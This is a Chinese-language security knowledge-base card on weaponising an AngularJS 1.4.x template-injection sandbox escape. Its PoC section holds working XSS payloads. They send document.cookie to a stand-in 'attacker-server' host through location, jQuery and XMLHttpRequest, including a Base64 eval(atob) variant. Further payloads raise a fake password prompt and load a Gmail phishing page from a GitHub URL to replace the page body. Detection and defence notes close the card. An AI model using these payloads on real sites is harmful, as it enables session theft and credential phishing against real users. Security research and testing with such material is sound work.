---
id: web-generic-xss-angularjs-sandbox-escape-charat-eval-weaponization
title: AngularJS 1.4.x 沙箱逃逸武器化：charAt=[].join + $eval 突破沙箱，Cookie 外带（location/$.get/XHR）、Base64 eval(atob) 长载荷与 XHR 拉钓鱼页替换 body
type: scenario
domain: web
path: web/generic/xss
technique: angularjs-charat-eval-sandbox-escape-weaponization
tags:
- xss
- angularjs
- sandbox-escape
- template-injection
- cookie-exfil
- phishing
- client-side
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1337
  verified_at: '2026-12-16T23:40:24+08:00'
  notes: 已对照原文全文与 3 张截图核对：{{ 7 * 7 }}→49、v1.4.0–v1.4.9 的 'a'.constructor.prototype.charAt=[].join + $eval('x=1} } };...') payload、prompt 套密码、document.cookie 外带三路（document.location/$.get/XMLHttpRequest）、Base64+eval(atob)、change/load 函数 XHR 拉钓鱼页替换 body、图01 alert(1)、图02 密码提示框、图03 仿 Google 登录页均与原文与截图一致；原文未给 CVE/版本区间元数据（仅实测 v1.4.0–v1.4.9），未设 affected_versions；dedup 重跑为 self duplicate，likely_duplicate 候选 web-generic-xss-angularjs-sandbox-escape 为 constructor.constructor 与 orderBy/fromCharCode 链、仅一句提及 $eval 旧变体，本卡为 charAt=[].join+$eval 变体并补全武器化，非同链；未独立复现。
url: /docs/web/generic/xss/web-generic-xss-angularjs-sandbox-escape-charat-eval-weaponization/
draft: false
kb_aliases:
- AngularJS Sandbox Bypasses
- weaponising AngularJS bypasses
- '''a''.constructor.prototype.charAt=[].join'
- AngularJS 沙箱逃逸武器化
- AngularJS XSS Cookie 外带
- AngularJS 钓鱼页面替换
- $eval 沙箱逃逸
---

## 一句话结论

AngularJS 1.6 之前的表达式沙箱可用 `{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}}`（原文在 v1.4.0–v1.4.9 验证）逃逸：覆写 `String.prototype.charAt` 让沙箱的标识符字符检查失效，再用 `$eval` 借 `x=1} } }` 跳出表达式上下文执行任意 JS；逃逸后可作 XSS 武器化——用 `document.location` / `$.get` / `XMLHttpRequest` 把 `document.cookie` 外带到攻击者服务器，用 Base64 + `eval(atob("..."))` 承载长 payload，或用 XHR 拉取远端钓鱼页再 `document.body.innerHTML=html` 替换成仿冒登录页。

## 原理

- **确认 XSS**：AngularJS（<1.6）把 `{{ 7 * 7 }}` 当表达式求值，回显 `49` 即确认 XSS / 客户端模板注入。
- **沙箱与 charAt 覆写**：带沙箱的 AngularJS（约 1.6.0 之前）在表达式求值前用 `charAt` 逐字符检查成员名，拒绝 `constructor` 等危险标识符；payload 第一段 `'a'.constructor.prototype.charAt=[].join` 把 `String.prototype.charAt` 换成 `Array.prototype.join`，字符检查被破坏，`$eval` 便可使用。
- **$eval 跳出上下文**：`$eval('x=1} } };alert(1)//')` 用 `} } }` 闭合 Angular 编译出的表达式/`with` 作用域块，接任意 JS 语句执行，`//` 注释掉剩余部分。把 `alert(1)` 换成任何 JS 即可。
- **武器化 1：伪造输入框套密码**：`prompt("Please enter your password:")` 弹出要求输入密码的对话框。
- **武器化 2：Cookie 外带**：会话 Cookie 若未设 HttpOnly，`document.cookie` 可读；外带方式：
  - `document.location="http://attacker-server/?"+document.cookie` —— 最危险但会把页面重定向走；
  - `$.get("http://attacker-server/?"+document.cookie)` —— 依赖页面 jQuery（部分版本/场景下处理不好）；
  - 纯 JS `XMLHttpRequest`（原文推荐，不依赖库版本）。
- **武器化 3：Base64 承载长 payload**：把整段 JS 用 Base64 编码放进 `eval(atob("..."))`，避免把所有代码塞在一行里、也便于排错和承载复杂逻辑。
- **武器化 4：钓鱼页面替换**：定义 `change(html){document.body.innerHTML=html}` 与 `load(url, callback)`（XHR GET 后回调），`load("https://.../Gmail_Phishing/master/index.php", change)` 把页面替换成仿 Gmail 登录页；整段同样 Base64 后塞进 `eval(atob(...))`。
- **修复**：Angular 1.6 起沙箱被移除（因为绕过太多），升级 AngularJS 可避免沙箱逃逸本身；但 XSS 仍需靠过滤用户输入防护。原文结论：武器化时最好不依赖 jQuery，用纯 JS 不受库版本变化影响。

## 触发条件

- 页面使用 AngularJS <1.6 且存在 `ng-app` 作用域内用户可控的 `{{ }}` 表达式注入（如服务端只做 HTML 转义未处理 `{}`）。
- 目标版本在带沙箱范围（原文实测 v1.4.0–v1.4.9）。
- 会话 Cookie 未设 HttpOnly 才可被 `document.cookie` 读取。
- CSP 允许 AngularJS 表达式求值（需 `unsafe-eval`）且允许向攻击者服务器发起请求。

## 利用步骤

1. 提交 `{{ 7 * 7 }}`，页面出现 `49` → 确认 AngularJS 表达式执行。
2. 注入 `{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}}`，弹窗 `1` → 沙箱逃逸成功。
3. 把 `alert(1)` 替换为任意 JS（prompt 套密码、读 `document.cookie`、外带等）。
4. 外带线路选一：`document.location`（会跳转、影响可用性）/ `$.get(...)`（依赖 jQuery）/ `XMLHttpRequest`（纯 JS，推荐）。
5. 长 payload 先 Base64，再放进 `eval(atob("..."))`。
6. 钓鱼：XHR 拉远端仿冒登录 HTML → `document.body.innerHTML=html` 替换页面。

## PoC

```html
<!-- 验证 XSS（Angular < 1.6） -->
{{ 7 * 7 }}

<!-- 沙箱逃逸（原文在 v1.4.0 - v1.4.9 验证） -->
{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}}

<!-- 伪造密码输入框 -->
{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };prompt("Please enter your password:")//');}}

<!-- Cookie 外带：location（会把页面跳走） -->
{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };document.location="http://attacker-server/?"+document.cookie//');}}

<!-- Cookie 外带：jQuery $.get -->
{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };$.get("http://attacker-server/?"+document.cookie)//');}}

<!-- Cookie 外带：纯 JS XMLHttpRequest -->
{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };var xhttp=new XMLHttpRequest();xhttp.open("GET", "http://attacker-server/?"+document.cookie, true); xhttp.send();//');}}

<!-- Base64 承载：eval(atob("...")) -->
{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };eval(atob("dmFyIHhodHRwPW5ldyBYTUxIdHRwUmVxdWVzdCgpO3hodHRwLm9wZW4oIkdFVCIsICJodHRwOi8vYXR0YWNrZXItc2VydmVyLz8iK2RvY3VtZW50LmNvb2tpZSwgdHJ1ZSk7IHhodHRwLnNlbmQoKTs")) //');}}
```

钓鱼页面替换的 JS（原文函数，整段 Base64 后放进 `eval(atob(...))`）：

```javascript
function change(html){
    document.body.innerHTML=html;
};
function load(url, callback) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (xhr.readyState === 4) {
            callback(xhr.response);
        }
    };
    xhr.open('GET', url, true);
    xhr.send('');
};
load("https://raw.githubusercontent.com/ashanahw/Gmail_Phishing/master/index.php", change);
```

替换后页面显示仿 Google 登录页（「One account. All of Google. / Sign in with your Google Account」）。

## 变体与关联

- 关联：[[web-generic-xss-angularjs-sandbox-escape]]（同族沙箱逃逸：constructor.constructor 与 charAt 覆写 + orderBy/fromCharCode 链；本卡是 `charAt=[].join` + `$eval('x=1} } };...')` 变体并补全武器化步骤）、[[web-generic-xss-angularjs-ng-include-src-expression]]、[[web-generic-xss-angularjs-profile-name-interpolation-window-name-eval-self-privilege-escalation]]、[[web-generic-xss-reflected-form-phishing-textarea-absorb]]（同源表单钓鱼）、[[web-generic-xss-data-exfiltration-jsonp-image-beacon-multi-channel]]。
- 变体：把 `alert(1)` 换成任何 JS；长 payload 用 Base64 + `atob`；不外带而直接改页面（`document.body.innerHTML`）做钓鱼。
- 边界：AngularJS ≥1.6 已移除沙箱（表达式可直接触达全局，无需此逃逸，但 CSP 仍可能拦）；严格 CSP 不允许 `unsafe-eval` 时 AngularJS 表达式不执行；HttpOnly Cookie 读不到；页面无 jQuery 时 `$.get` 不可用。

## 检测与防御

- 检测：请求/响应中出现 `{{`、`charAt=[].join`、`$eval(`、`x=1} } }`、`eval(atob(`、`document.cookie`、`XMLHttpRequest`、`document.body.innerHTML` 等特征；`ng-app` 页面中的用户可控插值。
- 防御：升级 AngularJS（1.6+ 已移除沙箱，但仍需修 XSS 根因）；不要将用户输入放进 Angular 模板/表达式（用 `ng-bind`/`ng-non-bindable` 或过滤 `{{`/`}}`）；部署不允许 `unsafe-eval` 的 CSP；Cookie 加 HttpOnly/SameSite；仅靠框架和安全响应头不能防 XSS，必须过滤用户输入。
